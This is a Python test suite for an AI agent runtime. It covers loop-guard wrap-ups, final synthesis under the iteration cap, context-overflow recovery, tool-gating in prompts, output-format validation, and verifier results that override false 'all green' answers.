# ---- graceful endings: an unsalvageable stall hard-stop wraps up early    ----
# ---- (tools-off synthesis turn), and max_iterations gets ONE final         ----
# ---- no-tools synthesis instead of "(no answer produced yet)"              ----
# ---- (live: house-search research child found the portal URLs, got two     ----
# ---- fetches blocked by the hard-stop, then died at the 8-iteration cap)   ----

def test_stall_hard_stop_unsalvageable_escalates_to_wrap_up():
    """No delegate route at all (single-model install / research child): after
    auto_delegate_after refused calls the run stops refusing and forces the
    tools-off synthesis turn. The old behavior kept refusing until the
    iteration cap returned '(no answer produced yet)'."""
    reader = _StallReader()
    script = _reads(6) + [                     # → final rung arms
        _tc("x.read", '{"n": 6}'),             # refused #1
        _tc("x.read", '{"n": 7}'),             # refused #2 → wrap-up
        _final("found so far: three portals"),
    ]
    reg = _Registry([], real={reader.name: reader})
    rt, seen = _runtime(reg, script)
    rt.config["budgets"] = {**rt.config["budgets"], "max_iterations": 60}
    rt.config["loop_guard"] = {"max_rejections": 6}
    schemas = []
    orig = rt._model_turn

    async def cap(messages, tools_schema, **kw):
        schemas.append(tools_schema)
        return await orig(messages, tools_schema, **kw)
    rt._model_turn = cap
    out = asyncio.run(rt.run("spin without progress",
                             work_root=tempfile.mkdtemp()))
    assert out["status"] == "ok"
    assert out["answer"] == "found so far: three portals"
    assert reader.exec_count == 6, "both post-arming reads are refused"
    assert schemas[-1] == [], "the turn after the refusal streak has tools OFF"
    tool_msgs = [m for turn in seen for m in turn if m.get("role") == "tool"]
    refusals = {m["content"] for m in tool_msgs
                if "stall hard-stop" in m["content"]
                or "stall_hard_stop guard" in m["content"]}
    assert len(refusals) == 2, "two refusals, then synthesis — not six"
    last_sys = [m for m in seen[-1] if m.get("role") == "system"]
    assert any("LOOP GUARD" in (m.get("content") or "") for m in last_sys), \
        "the wrap-up turn is announced with the findings digest"


def _iter_cap_rt(script, n, **agent_cfg):
    """Runtime with an n-iteration cap: n scripted tool turns exhaust it, the
    (n+1)-th scripted turn is the final synthesis. Returns (rt, seen, schemas,
    reader)."""
    reader = _StallReader()
    reg = _Registry([], real={reader.name: reader})
    rt, seen = _runtime(reg, script)
    rt.config["budgets"] = {**rt.config["budgets"], "max_iterations": n}
    if agent_cfg:
        rt.config["agent"] = agent_cfg
    schemas = []
    orig = rt._model_turn

    async def cap(messages, tools_schema, **kw):
        schemas.append(tools_schema)
        return await orig(messages, tools_schema, **kw)
    rt._model_turn = cap
    return rt, seen, schemas, reader


def test_max_iterations_triggers_final_synthesis():
    """The cap kills a run that gathered material → ONE no-tools turn
    summarizes the findings; the answer carries the partial marker."""
    script = _reads(4) + [_final("portals: homegate, comparis; "
                                 "unverified: current prices")]
    rt, seen, schemas, reader = _iter_cap_rt(script, 4)
    out = asyncio.run(rt.run("research houses", work_root=tempfile.mkdtemp()))
    assert out["status"] == "budget_exceeded"
    assert "max_iterations" in (out["error"] or "")
    assert out["budget"]["iterations"] == 5            # cap + 1, synthesis not ticked
    assert out["answer"].startswith("[Partial — iteration budget exhausted]")
    assert "portals: homegate" in out["answer"]
    assert len(schemas) == 5 and schemas[-1] == [], \
        "the synthesis turn runs with tools off"
    last_sys = [m for m in seen[-1] if m.get("role") == "system"]
    assert any("iteration budget is exhausted" in (m.get("content") or "")
               for m in last_sys), "the synthesis directive names the situation"


def test_final_synthesis_disabled_keeps_raw_cap_text():
    """agent.final_synthesis: false → the exact pre-feature termination text,
    no extra model turn."""
    rt, seen, schemas, _ = _iter_cap_rt(_reads(4), 4, final_synthesis=False)
    out = asyncio.run(rt.run("research houses", work_root=tempfile.mkdtemp()))
    assert out["status"] == "budget_exceeded"
    assert out["answer"].startswith("[Run terminated: max_iterations]")
    assert "(no answer produced yet)" in out["answer"]
    assert len(schemas) == 4, "no synthesis turn when disabled"


def test_final_synthesis_failure_falls_back_to_cap_text():
    """A synthesis turn that errors (backend down — here: exhausted script)
    must not change the ending: the plain termination text stands."""
    rt, seen, schemas, _ = _iter_cap_rt(_reads(4), 4)   # no 5th turn scripted
    out = asyncio.run(rt.run("research houses", work_root=tempfile.mkdtemp()))
    assert out["status"] == "budget_exceeded"
    assert out["answer"].startswith("[Run terminated: max_iterations]")
    assert len(schemas) == 5, "the synthesis turn was attempted"


def _context_overflow_rt(script):
    """One large tool result, then scripted context errors/final answers."""
    class _LargeReader(_StallReader):
        async def execute(self, args, ctx):
            self.exec_count += 1
            return ToolResult(status="ok", tool_name=self.name,
                              result={"text": "x" * 5000})

    reader = _LargeReader()
    rt, _ = _runtime(_Registry([], real={reader.name: reader}), [])
    rt.config["compaction"] = {"enabled": True, "max_result_chars": 2000,
                               "keep_last": 3, "every": 3}
    turns = list(script)
    seen, schemas = [], []

    async def fake(messages, tools_schema, **kw):
        seen.append(json.loads(json.dumps(messages)))
        schemas.append(tools_schema)
        item = turns.pop(0)
        if isinstance(item, Exception):
            raise item
        return {"message": item, "usage": {}}

    rt._model_turn = fake
    return rt, seen, schemas


def test_context_overflow_compacts_and_recovers_once():
    rt, seen, schemas = _context_overflow_rt([
        _tc("x.read", "{}"), ContextWindowExceeded("context full"),
        _final("FINAL ANSWER: recovered")])
    events = []

    async def on_event(ev):
        events.append(ev)

    out = asyncio.run(rt.run("research", work_root=tempfile.mkdtemp(),
                             on_event=on_event))
    assert out["status"] == "ok"
    assert out["answer"].endswith("FINAL ANSWER: recovered")
    assert out["answer"].startswith("[Recovered after context window exhaustion]")
    assert len(schemas) == 3 and schemas[-1] == []
    assert any("__compacted__" in (m.get("content") or "")
               for m in seen[-1] if m.get("role") == "tool")
    assert any(e["type"] == "compaction" and e["data"].get("emergency")
               for e in events)


def test_context_overflow_failed_recovery_keeps_error_and_stops():
    rt, _, schemas = _context_overflow_rt([
        _tc("x.read", "{}"), ContextWindowExceeded("context full"),
        ContextWindowExceeded("still full")])
    out = asyncio.run(rt.run("research", work_root=tempfile.mkdtemp()))
    assert out["status"] == "error"
    assert out["answer"].startswith("[Internal error: ContextWindowExceeded")
    assert len(schemas) == 3, "one overflow and one failed recovery, never a loop"


def _bare_run_state(with_tool_output):
    rs = RunState(budget=Budget(max_iterations=1, max_wall_clock_s=0.0,
                                max_cost_usd=0.0, max_total_tokens=0))
    rs.messages = [{"role": "user", "content": "hi"}]
    if with_tool_output:
        rs.messages.append({"role": "tool", "name": "x.read",
                            "content": "some content"})
    return rs


def test_final_synthesis_skips_runs_without_tool_output():
    """Nothing gathered → no extra model turn, the cap text stands (a run
    that never produced a tool result has nothing to summarize)."""
    rt, seen = _runtime(_Registry([]), [])
    rs = _bare_run_state(with_tool_output=False)
    assert asyncio.run(rt._final_synthesis(rs)) is None
    assert seen == [], "no model call for an untouched run"


def test_final_synthesis_ignores_tool_call_emissions():
    """The model re-issuing a tool call on the no-tools synthesis turn gets
    no second chance — None, the caller keeps the cap text."""
    rt, _ = _runtime(_Registry([]), [])
    rs = _bare_run_state(with_tool_output=True)

    async def toolly(messages, tools_schema, **kw):
        return {"message": _tc("x.read", "{}"), "usage": {}}
    rt._model_turn = toolly
    assert asyncio.run(rt._final_synthesis(rs)) is None


# ---- on_run_end plugin hook: the loop fires it once per run, on every ----
# ---- terminal path, with the request id and the tools the run used     ----

def test_on_run_end_fires_with_payload():
    from runtime import hooks
    fired = []

    def capture(payload):
        fired.append(payload)
    assert hooks.register("on_run_end", capture)
    try:
        rt, _ = _runtime(_Registry(["fs.read"]),
                         [_tc("fs.read", "{}"), _final("done")])
        out = asyncio.run(rt.run("hook test", work_root=tempfile.mkdtemp()))
    finally:
        hooks.unregister("on_run_end", capture)
    assert out["status"] == "ok"
    assert len(fired) == 1, "exactly once per run"
    assert fired[0]["request_id"] and fired[0]["status"] == "ok"
    assert fired[0]["tools"] == ["fs.read"]


def test_on_run_end_fires_on_budget_exceeded():
    """Cleanup must not depend on a clean finish — the cap path fires too."""
    from runtime import hooks
    fired = []

    def capture(payload):
        fired.append(payload)
    hooks.register("on_run_end", capture)
    try:
        rt, _ = _runtime(_Registry(["fs.read"]),
                         [_tc("fs.read", json.dumps({"n": i}))
                          for i in range(6)])
        rt.config = dict(rt.config)
        rt.config["budgets"] = {**rt.config["budgets"], "max_iterations": 2}
        rt.config["agent"] = {"final_synthesis": False}
        out = asyncio.run(rt.run("hook test", work_root=tempfile.mkdtemp()))
    finally:
        hooks.unregister("on_run_end", capture)
    assert out["status"] == "budget_exceeded"
    assert len(fired) == 1 and fired[0]["status"] == "budget_exceeded"


# ---- tools_used: gate-refused calls carry the " (blocked)" suffix ------------
# Eval scoring consumes the run's tools_used list — a refused call recorded
# bare is indistinguishable from an executed one (a mis-scored eval resulted).

def test_tools_used_marks_gate_refused_call_blocked():
    # fs.read is not in the run's allowlist → AllowlistGate refuses it.
    rt, _ = _runtime(_Registry(["fs.read", "fs.write"]),
                     [_tc("fs.read", "{}"), _final("recovered")])
    out = asyncio.run(rt.run("do a thing", tools=["fs.write"]))
    assert out["status"] == "ok"
    assert out["tools_used"] == ["fs.read (blocked)"]


def test_tools_used_executed_calls_stay_bare(tmp_path):
    from tools.fs.ops import FsRead
    (tmp_path / "a.txt").write_text("v1")
    rt, _ = _runtime(_Registry([], real={"fs.read": FsRead()}),
                     [_tc("fs.read", json.dumps({"path": "a.txt"})),
                      _final("done")])
    out = asyncio.run(rt.run("read", work_root=str(tmp_path)))
    assert out["status"] == "ok"
    assert out["tools_used"] == ["fs.read"]


def test_tools_used_marks_loop_guard_refusal_blocked(tmp_path):
    """A duplicate-guard refusal (guard_refused path) is suffixed too — only
    the two executed reads stay bare."""
    from tools.fs.ops import FsRead
    (tmp_path / "a.txt").write_text("v1")
    rd = json.dumps({"path": "a.txt"})
    script = [_tc("fs.read", rd), _tc("fs.read", rd),
              _tc("fs.read", rd),          # blocked: same gen, third identical
              _final("recovered")]
    rt, _ = _runtime(_Registry([], real={"fs.read": FsRead()}), script)
    out = asyncio.run(rt.run("loop test", work_root=str(tmp_path)))
    assert out["status"] == "ok"
    assert out["tools_used"] == ["fs.read", "fs.read", "fs.read (blocked)"]


# ---- reachable-tool prompt gating ------------------------------------------
# Restricted runs (stub-tool evals, narrowed sub-agents, explicit --tools)
# must not receive prompt blocks advertising tools that cannot be called.

def test_restricted_toolset_omits_unavailable_prompt_blocks(monkeypatch, tmp_path):
    from tools.model import catalog as model_catalog
    probed = []

    async def fake_live_slot(cfg, slot="specialist"):
        probed.append(slot)
        return {"alias": "local-specialist", "serving": "qwen-coder",
                "strengths": ["coding"]}

    monkeypatch.setattr(model_catalog, "live_slot", fake_live_slot)
    reg = _Registry([
        "bfcl.requests_get", "fs.read", "code.check", "skill.load",
        "architect", "specialist.delegate", "agent.spawn",
    ])
    rt, seen = _runtime(reg, [_final("ok")])
    rt.skill_catalog = "SKILLCATALOG_BODY"
    rt.skills = {"j-space": object()}
    rt.config = {
        **rt.config,
        "architect": {"threshold": 3, "mode": "auto"},
        "tools": {"code": {"brain_mode": "verify"}},
        "models": {"presets": {"s": {"alias": "local-specialist",
                                     "strengths": ["coding"]}},
                   "strengths": {"coding": "code synthesis"}},
        "tool_selection": {"mode": "all",
                           "routing_nudge": {"enabled": True,
                                             "code_keywords": ["implement"]}},
    }

    out = asyncio.run(rt.run(
        "Please implement an IP lookup client",
        tools=["bfcl.requests_get"],
        work_root=str(tmp_path),
    ))
    assert out["status"] == "ok"
    all_sys = "\n".join(str(m.get("content") or "") for m in seen[0]
                        if m.get("role") == "system")
    assert "Your workspace" not in all_sys
    assert "SKILLCATALOG_BODY" not in all_sys
    assert "Complexity gate" not in all_sys
    assert "Specialist model:" not in all_sys
    assert "Strength tags" not in all_sys
    assert "Toolset note for this run" not in all_sys
    assert "specialist.delegate" not in all_sys
    assert probed == []


def test_restricted_toolset_keeps_matching_blocks_only(monkeypatch, tmp_path):
    from tools.model import catalog as model_catalog

    async def fake_live_slot(cfg, slot="specialist"):
        if slot == "specialist":
            return {"alias": "local-specialist", "serving": "qwen-coder",
                    "strengths": ["coding"]}
        return None

    monkeypatch.setattr(model_catalog, "live_slot", fake_live_slot)
    reg = _Registry([
        "fs.read", "skill.load", "architect", "specialist.delegate", "agent.spawn",
    ])
    rt, seen = _runtime(reg, [_final("a"), _final("b"), _final("c"), _final("d")])
    rt.skill_catalog = "SKILLCATALOG_BODY"
    rt.skills = {"j-space": object()}
    rt.config = {
        **rt.config,
        "architect": {"threshold": 3, "mode": "auto"},
        "models": {"strengths": {"coding": "code synthesis"}},
    }

    # fs.read keeps workspace note, omits skills/architect/routing
    asyncio.run(rt.run("check files", tools=["fs.read"], work_root=str(tmp_path)))
    sys_fs = "\n".join(str(m.get("content") or "") for m in seen[-1]
                       if m.get("role") == "system")
    assert "Your workspace" in sys_fs
    assert "SKILLCATALOG_BODY" not in sys_fs
    assert "Complexity gate" not in sys_fs
    assert "Specialist model:" not in sys_fs

    # architect without skill.load keeps Complexity gate, omits j-space nudge
    asyncio.run(rt.run("plan it", tools=["architect"]))
    sys_arch = seen[-1][0]["content"]
    assert "Complexity gate" in sys_arch
    assert 'skill.load("j-space")' not in sys_arch
    assert "SKILLCATALOG_BODY" not in sys_arch

    # specialist.delegate alone gets Specialist model without Strength tags
    asyncio.run(rt.run("route it", tools=["specialist.delegate"]))
    sys_del = seen[-1][0]["content"]
    assert "Specialist model: qwen-coder" in sys_del
    assert "Strength tags" not in sys_del

    # agent.spawn alone gets Strength tags without Specialist model
    asyncio.run(rt.run("spawn it", tools=["agent.spawn"]))
    sys_sp = seen[-1][0]["content"]
    assert "Strength tags" in sys_sp
    assert "Specialist model:" not in sys_sp


def test_expandable_auto_mode_stays_byte_identical_with_prewarm(monkeypatch):
    from runtime import prewarm
    from tools.model import catalog as model_catalog

    async def fake_live_slot(cfg, slot="specialist"):
        if slot == "specialist":
            return {"alias": "local-specialist", "serving": "qwen-coder",
                    "strengths": ["coding"]}
        return None

    monkeypatch.setattr(model_catalog, "live_slot", fake_live_slot)
    reg = _Registry([
        "fs.list", "skill.load", "tools.load", "architect",
        "specialist.delegate", "agent.spawn",
    ])
    rt, seen = _runtime(reg, [_final("ok")])
    rt.skill_catalog = "SKILLCATALOG_BODY"
    rt.skills = {"j-space": object()}
    rt.config = {
        **rt.config,
        "architect": {"threshold": 3, "mode": "auto"},
        "models": {"strengths": {"coding": "code synthesis"}},
        "tool_selection": {"mode": "auto",
                           "core_namespaces": ["fs.list", "skill.load", "tools.load"],
                           "keyword_namespaces": {"architect": ["refactor"],
                                                  "specialist": ["refactor"]}},
    }
    rt.selector = ToolSelector(rt.registry, rt.config)

    pw_msgs, _ = asyncio.run(prewarm.prepare_turn(
        rt, model="local-orchestrator", think=False, requested=None,
        is_admin=True, disabled=set()))
    asyncio.run(rt.run("refactor this helper"))
    assert pw_msgs[0]["content"] == seen[0][0]["content"]
    assert "SKILLCATALOG_BODY" in seen[0][0]["content"]
    assert "Complexity gate" in seen[0][0]["content"]
    assert "Specialist model: qwen-coder" in seen[0][0]["content"]
    assert "Strength tags" in seen[0][0]["content"]


def test_disabled_tools_omit_matching_prompt_blocks():
    reg = _Registry(["fs.read", "skill.load", "architect", "tools.load"])
    rt, seen = _runtime(reg, [_final("ok"), _final("ok")])
    rt.skill_catalog = "SKILLCATALOG_BODY"
    rt.skills = {"j-space": object()}
    rt.config = {**rt.config, "architect": {"threshold": 3, "mode": "auto"}}
    asyncio.run(rt.run("hi"))
    assert "SKILLCATALOG_BODY" in seen[0][0]["content"]
    assert "Complexity gate" in seen[0][0]["content"]
    asyncio.run(rt.run("hi", disabled_tools={"skill.load", "architect"}))
    sys0 = seen[1][0]["content"]
    assert "SKILLCATALOG_BODY" not in sys0
    assert "Complexity gate" not in sys0


# ---- live _think_aliases and _model_sem after DB preset reload --------------
# web/server.py calls preset_store.load_into_config(runtime.config) AFTER
# AgentRuntime.__init__(); DB presets (local-preset-*) must still get the
# thinking switch in model_client + CapGuard and inherit local concurrency.

def test_think_aliases_and_concurrency_track_post_init_db_presets():
    from runtime.final_guards import CompletionCapGuard, GuardContext
    from runtime.run_state import RunState

    rt, _ = _runtime(_Registry([]), [])
    rt._think_switch_live = True
    rt._local_concurrency = {"local-specialist": 1}
    rt._local_aliases = frozenset(rt._local_concurrency)
    rt.config = {**rt.config, "models": {"presets": {}, "slots": {}}}

    target = "local-preset-specialist-saber"
    assert target not in rt._think_aliases
    assert rt._model_sem(target) is None

    # Simulate load_into_config() / Admin UI adding a Saber preset after boot.
    rt.config["models"]["presets"]["specialist-saber"] = {
        "alias": "local-specialist",
        "backend": "saber",
        "caps": {"thinking": True},
    }
    assert target in rt._think_aliases
    sem = rt._model_sem(target)
    assert sem is not None and sem._value == 1

    gctx = GuardContext(
        runtime=rt, ctx=None, cfg={}, user_message="solve",
        depth=1, eff_model=target,
        turn={"finish_reason": "length", "usage": {"completion_tokens": 8192}},
        call_think=True)
    nudge = asyncio.run(CompletionCapGuard(gctx).check(RunState(budget=None), ""))
    assert nudge is not None
    assert nudge.think_off is True
    assert nudge.data["think_off"] is True

    # Hot-disabling caps.thinking takes effect immediately on the next turn.
    rt.config["models"]["presets"]["specialist-saber"]["caps"]["thinking"] = False
    assert target not in rt._think_aliases
    nudge2 = asyncio.run(CompletionCapGuard(gctx).check(RunState(budget=None), ""))
    assert nudge2 is not None
    assert nudge2.think_off is False
    assert nudge2.data["think_off"] is False


def test_output_validation_survives_closed_todos(tmp_path):
    events = []

    async def record(event):
        events.append(event)

    rt, seen = _runtime(_Registry([], real={"todos": TodosTool()}), [
        _tc("todos", '{"requirements":[]}'),
        _final("FINAL ANSWER: 500 Skies"),
        _final("Published in 2009.\nFINAL ANSWER: Five Hundred Skies"),
    ])
    out = asyncio.run(rt.run("Give the complete title. Write the numbers in plain text.",
                             work_root=str(tmp_path), on_event=record))
    assert out["status"] == "ok" and out["answer"].endswith("Five Hundred Skies")
    assert len(seen) == 3 and not out["open_must"]
    assert [e["data"]["retry"] for e in events if e["type"] == "output_validation"] == [True]


def test_output_validation_retries_once_then_reports_unverified(tmp_path):
    rt, seen = _runtime(_Registry([], real={"todos": TodosTool()}), [
        _tc("todos", '{"requirements":[]}'), _final("bad"), _final("still invalid")])
    out = asyncio.run(rt.run("Return as valid JSON.", work_root=str(tmp_path)))
    assert out["status"] == "unverified"
    assert out["answer"] == "still invalid" and len(seen) == 3


def test_output_validation_can_be_ablated(tmp_path):
    for config, off in [({"output_validation": False}, []), ({}, ["output_validation"])]:
        rt, _ = _runtime(_Registry([], real={"todos": TodosTool()}), [
            _tc("todos", '{"requirements":[]}'), _final("bad")])
        rt.config["agent"] = config
        out = asyncio.run(rt.run("Return as valid JSON.", guards_off=off, work_root=str(tmp_path)))
        assert out["status"] == "ok"


def test_task_snapshot_repeated_evidence_across_queries(tmp_path):
    class Search(_StubTool):
        read_only = True

        async def execute(self, args, ctx):
            return ToolResult("ok", [{"url": "https://example.org/a", "title": "same result"}])

    for enabled in (True, False):
        rt, seen = _runtime(_Registry([], real={"web.search": Search("web.search")}), [
            *[_tc("web.search", json.dumps({"query": q}))
              for q in ("apples", "oranges", "lemons", "cherries")], _final("fruit")])
        rt.config["agent"] = {"task_state": enabled}
        out = asyncio.run(rt.run("Find fruit.", work_root=str(tmp_path)))
        assert out["status"] == "ok"
        snapshots = [m["content"] for m in seen[-1]
                     if str(m.get("content")).startswith("[Task snapshot]")]
        assert len(snapshots) == int(enabled)
        if enabled:
            assert "one missing fact" in snapshots[0] and "web.search #1" in snapshots[0]


@pytest.mark.parametrize("prompt,expected_ok,expected_not", [
    ("How many hundreds are in 42,100?", "for 4,200 -> OK: 42 (count of hundreds)", "NOT: 4200"),
    ("How many hundred meters?", "for 4,200 -> OK: 42 (count of hundreds)", "NOT: 4200"),
    ("How many thousands are in 42,100?", "for 42,000 -> OK: 42 (count of thousands)", "NOT: 42000"),
    ("How many thousand hours?", "for 42,000 -> OK: 42 (count of thousands)", "NOT: 42000"),
    ("How many millions are in 42,100?", "for 42,000,000 -> OK: 42 (count of millions)", "NOT: 42000000"),
    ("How many million dollars?", "for 42,000,000 -> OK: 42 (count of millions)", "NOT: 42000000"),
    ("How many billions are in 42,100?", "for 42,000,000,000 -> OK: 42 (count of billions)", "NOT: 42000000000"),
    ("How many billion?", "for 42,000,000,000 -> OK: 42 (count of billions)", "NOT: 42000000000"),
])
def test_scale_specific_output_spec_examples(prompt, expected_ok, expected_not):
    from runtime.run_setup import format_output_spec_requirement
    from runtime.todos import MAX_REQ
    req = format_output_spec_requirement(prompt)
    assert req is not None and expected_ok in req and expected_not in req
    assert "42,100" not in req and len(req) <= MAX_REQ


def test_can_run_parallel_serializes_gpu_exclusive_tools():
    from runtime import loop as loop_mod
    from runtime.tool_base import Tool

    normal = [{"name": "fs.read"}, {"name": "web.search"}]
    assert loop_mod._can_run_parallel({"enabled": True}, normal) is True
    assert loop_mod._can_run_parallel(True, normal) is True
    assert loop_mod._can_run_parallel({"enabled": False}, normal) is False
    assert loop_mod._can_run_parallel({"enabled": True}, [normal[0]]) is False

    for exclusive in (
        "specialist.delegate",
        "code.delegate",
        "model.use",
        "model.measure",
        "serve.start",
        "serve.stop",
        "image.generate",
        "audio.speak",
    ):
        batch = [{"name": "agent.fanout"}, {"name": exclusive}, {"name": "chain.run"}]
        assert loop_mod._can_run_parallel({"enabled": True}, batch) is False

    class _CustomGpuTool(Tool):
        name = "custom.gpu_op"
        gpu_exclusive = True
        description = "custom gpu tool"
        parameters = {"type": "object", "properties": {}}

        async def execute(self, args, context):
            return ToolResult(status="ok", result={})

    assert loop_mod._can_run_parallel(
        {"enabled": True},
        [{"name": "custom.gpu_op"}, {"name": "fs.read"}],
        registry={"custom.gpu_op": _CustomGpuTool()},
    ) is False


def test_vague_deletion_offers_clarification_then_restores_tools():
    from tools.ask.user import AskUserTool

    class Provider:
        async def ask(self, run_id, questions, emit):
            return {"target": {"text": "March report"}}

    registry = _Registry(["fs.list"], real={"ask.user": AskUserTool()})
    rt, _ = _runtime(registry, [
        _tc("ask.user", json.dumps({"questions": [{"text": "Which report?", "id": "target"}]})),
        _final("I need the report path.")])
    offered = []
    model = rt._model_turn

    async def observe(messages, tools_schema, **kwargs):
        offered.append({item["function"]["name"] for item in tools_schema})
        return await model(messages, tools_schema, **kwargs)

    rt._model_turn = observe
    asyncio.run(rt.run("Please delete the report.", tools=["ask.user", "fs.list"],
                       ask_provider=Provider()))
    assert offered[:2] == [{"ask.user"}, {"ask.user", "fs.list"}]


def test_verifier_failure_overrides_green_delegate_and_stall_advice(tmp_path):
    class Verified(_EscapeStub):
        async def execute(self, args, ctx):
            return ToolResult(status="ok", tool_name=self.name, result={"verified": True})

    async def hook(answer):
        return False, "one test failed in the checker"

    tools = [Verified("specialist.delegate"), _StallReader(), _EscapeStub("code.check")]
    script = [_tc("specialist.delegate", '{"task":"build"}'),
              _tc("code.check", '{"command":"pytest"}'), _final("done"),
              *_reads(2), _final("All checks are green.")]
    rt, seen = _runtime(_Registry([], real={t.name: t for t in tools}), script)
    rt.config["loop_guard"] = {"max_rejections": 6}
    out = asyncio.run(rt.run("solve it", work_root=str(tmp_path),
                             verify={"hook": hook, "max_checks": 2}))
    assert out["status"] == "unverified" and out["verified"] is False
    assert out["answer"].startswith("[NOT VERIFIED")
    assert "one test failed" in out["answer"]
    assert "checks are green" not in out["answer"]
    system = [m["content"] for m in seen[-1] if m["role"] == "system"]
    assert any("run verifier failed" in m for m in system)
    assert not any("this task is DONE" in m for m in system)


def test_streamed_verifier_rejects_draft_before_publication(tmp_path):
    rt, _ = _runtime(_Registry([]), [])
    events = []

    async def stream(messages, tools, on_token, **kwargs):
        await on_token("All tests passed.")
        return {"message": _final("All tests passed."), "usage": {}}

    async def capture(event):
        events.append(event)

    async def hook(answer):
        return False, "missing artifact"

    rt._model_turn_streaming = stream
    out = asyncio.run(rt.run("solve it", work_root=str(tmp_path), stream=True,
                             on_event=capture, verify={"hook": hook, "max_checks": 1}))
    assert out["status"] == "unverified"
    assert not any(e["type"] == "token" for e in events)
    finish = next(e["data"] for e in events if e["type"] == "run_finish")
    assert finish["answer"] == out["answer"]
    assert "missing artifact" in finish["answer"]
    assert "All tests passed" not in finish["answer"]


def test_failed_parent_command_revokes_delegate_wrapup():
    class Reply(_EscapeStub):
        async def execute(self, args, ctx):
            data = ({"verified": True} if self.name == "specialist.delegate"
                    else {"exit_code": 1, "ok": False})
            return ToolResult(status="ok", tool_name=self.name, result=data)

    script = [_tc("specialist.delegate", '{"task":"build"}'),
              _tc("code.check", '{"command":"pytest"}'), *_reads(2), _final("tests failed")]
    out, _, events, _, seen = _stall_stop_rt(
        script, [Reply("specialist.delegate"), Reply("code.check"), _StallReader()])
    assert out["answer"] == "tests failed"
    assert any(e["type"] == "stall_check" for e in events)
    assert not any("checks are green" in (m.get("content") or "") for m in seen[-1])


def test_budget_synthesis_cannot_override_failed_verifier(tmp_path):
    async def hook(answer):
        return False, "test suite failed"

    async def synthesis(*args, **kwargs):
        return "Everything is green"

    rt, _ = _runtime(_Registry([]), [_final("done")])
    rt.config["budgets"] = {**CFG["budgets"], "max_iterations": 1}
    rt._final_synthesis = synthesis
    out = asyncio.run(rt.run("solve it", work_root=str(tmp_path),
                             verify={"hook": hook, "max_checks": 3}))
    assert out["status"] == "budget_exceeded" and out["verified"] is False
    assert "test suite failed" in out["answer"]
    assert "Everything is green" not in out["answer"]


@pytest.mark.parametrize(("prompt", "reply"), [
    ("Return only the number.", "42"),
    ("Return only the three plain lines.", "a\nb\nc"),
    ("Output as JSON.", '{"done":true}'),
])
def test_simple_output_contract_closes_without_todo_tool(prompt, reply):
    rt, seen = _runtime(_Registry([], real={"todos": TodosTool()}), [_final(reply)])
    out = asyncio.run(rt.run(prompt, work_root=tempfile.mkdtemp()))
    assert len(seen) == 1 and out["status"] == "ok" and not out["open_must"]


def test_mixed_format_contract_needs_human_language_check():
    from runtime.run_setup import mechanical_format
    from runtime.task_state import OutputSpec
    prompt = "Return only the number. Copy the exact wording."
    assert not mechanical_format(prompt, OutputSpec.parse(prompt))


def test_invalid_mechanical_format_gets_specific_retry_and_terminal_veto():
    rt, seen = _runtime(_Registry([], real={"todos": TodosTool()}), [_final("wrong"), _final("wrong")])
    out = asyncio.run(rt.run("Return only the number.", work_root=tempfile.mkdtemp()))
    assert len(seen) == 2 and out["status"] == "unverified"
    assert out["open_must"]


def test_nemochonk_bare_tool_retry_never_executes_text():
    bare = 'code.run[ARGS]{"command":"python -m pytest"}'
    rt, seen = _runtime(_Registry(["code.run"]), [_final(bare), _final("done")])
    out = asyncio.run(rt.run("q"))
    assert out["answer"] == "done" and len(seen) == 2
    assert any("did not run" in (m.get("content") or "") for m in seen[1])
    assert not any(m["role"] == "tool" for m in seen[1])
    rt, seen = _runtime(_Registry(["code.run"]), [_final(bare), _final(bare)])
    out = asyncio.run(rt.run("q"))
    assert out["status"] == "unverified" and len(seen) == 2
    assert "never executed" in out["answer"]


def test_nemochonk_tool_examples_stay_prose():
    for text in ('Example: code.run[ARGS]{}', 'other[ARGS]{}',
                 'code.run[ARGS]{} is an example', 'code.run[ARGS]{} or {}'):
        rt, seen = _runtime(_Registry(["code.run"]), [_final(text)])
        assert asyncio.run(rt.run("q"))["answer"] == text
        assert len(seen) == 1

def test_nemochonk_retry_records_marker_without_arguments():
    for prefix in ("", "[TOOL_CALLS]"):
        events = []

        async def on_event(event):
            events.append(event)

        bare = prefix + 'fs.list[ARGS]{"path":"private-directory"}'
        rt, _ = _runtime(_Registry(["fs.list"]), [_final(bare), _final("done")])
        asyncio.run(rt.run("q", on_event=on_event))
        data = next(e["data"] for e in events if e["type"] == "markup_leak")
        assert data["tool"] == "fs.list"
        assert data["tool_calls_marker_present"] is bool(prefix)
        assert "private-directory" not in str(data)
